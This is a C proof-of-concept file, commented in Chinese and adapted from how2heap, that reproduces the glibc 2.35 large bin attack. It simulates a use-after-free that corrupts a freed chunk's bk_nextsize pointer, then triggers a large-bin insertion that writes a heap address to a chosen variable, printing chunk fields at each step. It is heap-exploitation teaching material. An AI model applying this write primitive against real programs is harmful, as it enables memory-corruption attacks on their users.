/*
 * large_bin_attack.c —— glibc 2.35 Large Bin Attack 复现 PoC
 *
 * 本文件改编自 how2heap（glibc_2.35/large_bin_attack.c），
 * 核心调用顺序与 how2heap 完全一致，仅补充了关键地址 / chunk 字段的打印，
 * 以及供 gdb 断点使用的 checkpoint() 观察点。
 *
 * 参考：
 *   - how2heap: https://github.com/shellphish/how2heap/blob/master/glibc_2.35/large_bin_attack.c
 *   - CTF-Wiki Large Bin Attack: https://ctf-wiki.org/pwn/linux/user-mode/heap/glibcheap/large-bin-attack/
 *   - dangokyo, "A revisit to large bin attack for after glibc 2.30"
 *
 * 环境：Ubuntu 22.04 / glibc 2.35
 * 编译：gcc -g -O0 -o large_bin_attack large_bin_attack.c
 *
 * 攻击效果：
 *   在 glibc >= 2.30 中，常规 large bin 插入路径新增了两条完整性检查；
 *   但只要待插入的 chunk 比该 large bin 中最小的 chunk 还小，就会走
 *   "smallest" 分支，该分支不检查 bk_nextsize，可把 victim chunk 的
 *   地址写到 (被篡改的 bk_nextsize + 0x20) 处。
 *   本 PoC 把栈变量 target 覆盖为 p2 的 chunk 地址（一个很大的数值）。
 */

#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <assert.h>

/* 攻击目标：一个普通的 8 字节全局/栈变量，演示中被写成一个巨大的堆地址 */
static size_t  target = 0;

/* 关键 chunk 指针，便于 gdb 中直接观察（-O0 下不会被优化掉） */
static size_t *p1 = NULL;
static size_t *p2 = NULL;

/* gdb 断点：在每个关键阶段停一次，观察 heap / large bin 链表 */
__attribute__((noinline)) static void checkpoint(int n)
{
    (void)n;
}

static void print_chunk(const char *name, size_t *p)
{
    /* p 是用户数据指针，chunk 头在 p - 2 * sizeof(size_t) */
    printf("    %-4s user=%p chunk=%p prev_size=0x%lx size=0x%lx "
           "fd=%p bk=%p fd_nextsize=%p bk_nextsize=%p\n",
           name, (void *)p, (void *)(p - 2), (unsigned long)p[-2],
           (unsigned long)p[-1],
           (void *)p[0], (void *)p[1], (void *)p[2], (void *)p[3]);
}

int main(void)
{
    /* 关闭缓冲，避免 stdio 的缓冲区影响堆布局观察 */
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    printf("=====================================================================\n");
    printf(" glibc 2.35 Large Bin Attack PoC（改编自 how2heap glibc_2.35）\n");
    printf("=====================================================================\n\n");

    printf("[*] 攻击目标：target 全局变量\n");
    printf("    &target = %p, 初始值 = 0x%lx (%lu)\n\n", (void *)&target,
           (unsigned long)target, (unsigned long)target);

    printf("[*] 关键 size 说明：\n");
    printf("    malloc(0x428) -> chunk 0x430，malloc(0x418) -> chunk 0x420\n");
    printf("    二者都 >= 0x400（large bin 下界）且 > tcache 上限 0x410，\n");
    printf("    因此 free 后只会进 unsorted bin，不会进 tcache。\n\n");

    /* ---------- phase 1: 初始布局 ---------- */
    printf("[1] p1 = malloc(0x428)\n");
    p1 = malloc(0x428);
    printf("[1] guard1 = malloc(0x18)   /* 防止 free(p1) 时与相邻 chunk 合并 */\n");
    malloc(0x18);

    printf("[2] p2 = malloc(0x418)      /* 比 p1 小，但属于同一个 large bin（索引 64） */\n");
    p2 = malloc(0x418);
    printf("[2] guard2 = malloc(0x18)   /* 防止 free(p2) 时与 top chunk 合并 */\n");
    malloc(0x18);

    printf("\n[*] 初始堆布局：\n");
    print_chunk("p1", p1);
    print_chunk("p2", p2);
    checkpoint(1);

    /* ---------- phase 2: p1 进入 unsorted bin ---------- */
    printf("\n[3] free(p1)   /* p1(0x430) 进入 unsorted bin */\n");
    free(p1);
    printf("[*] free(p1) 之后：\n");
    print_chunk("p1", p1);
    checkpoint(2);

    /* ---------- phase 3: p1 被整理进 large bin ---------- */
    printf("\n[4] g3 = malloc(0x438)   /* 请求 0x440，比 p1 大，无法从 p1 切分；\n");
    printf("                          unsorted bin 整理时把 p1 挂入 large bin(64) */\n");
    size_t *g3 = malloc(0x438);
    printf("    g3 = %p\n", (void *)g3);
    printf("[*] p1 进入 large bin 之后（fd/bk 指向 bin head，位于 libc；\n");
    printf("    fd_nextsize/bk_nextsize 在只有它一个 chunk 时指向自己）：\n");
    print_chunk("p1", p1);
    checkpoint(3);

    /* ---------- phase 4: p2 进入 unsorted bin ---------- */
    printf("\n[5] free(p2)   /* p2(0x420) 进入 unsorted bin，等待下一次 malloc 时被整理 */\n");
    free(p2);
    printf("[*] free(p2) 之后：\n");
    print_chunk("p2", p2);
    printf("[*] 此时 large bin(64) 中有 p1(0x430)，unsorted bin 中有 p2(0x420)\n");
    checkpoint(4);

    /* ---------- phase 5: 模拟 UAF，篡改 p1->bk_nextsize ---------- */
    printf("\n[6] 漏洞点：p1 已经被 free，但仍可通过 UAF 写其数据区。\n");
    printf("    p1[3] 即 p1->bk_nextsize（chunk 偏移 0x28），改写为 &target - 0x20；\n");
    printf("    p1[3] 等价于 p1->bk_nextsize。\n");
    p1[3] = (size_t)(&target - 4);
    printf("    p1[3] = %p = &target - 0x20\n", (void *)p1[3]);
    printf("[*] 篡改后：\n");
    print_chunk("p1", p1);
    checkpoint(5);

    /* ---------- phase 6: 触发插入，完成攻击 ---------- */
    printf("\n[7] g4 = malloc(0x438)   /* 再次整理 unsorted bin：\n");
    printf("                          p2(0x420) 进入 large bin(64)。由于 0x420 < 0x430，\n");
    printf("                          走 \"smallest\" 分支：victim->bk_nextsize->fd_nextsize = victim\n");
    printf("                          即 *(bk_nextsize + 0x20) = *(target) = p2 chunk 地址 */\n");
    size_t *g4 = malloc(0x438);
    printf("    g4 = %p（从 top chunk 分配，不经过 p2）\n", (void *)g4);
    printf("[*] 攻击后：\n");
    print_chunk("p1", p1);
    print_chunk("p2", p2);
    checkpoint(6);

    printf("\n[8] 结果验证：\n");
    printf("    &target = %p, target = 0x%lx (%lu) = %p\n", (void *)&target,
           (unsigned long)target, (unsigned long)target, (void *)target);
    printf("    p2 chunk = %p\n", (void *)(p2 - 2));
    assert((size_t)(p2 - 2) == target);
    printf("[+] 断言通过：target 已被覆盖为 p2 的 chunk 地址（一个很大的堆地址）\n");
    printf("[+] Large Bin Attack（glibc 2.35，smallest 分支）复现成功！\n\n");

    return 0;
}
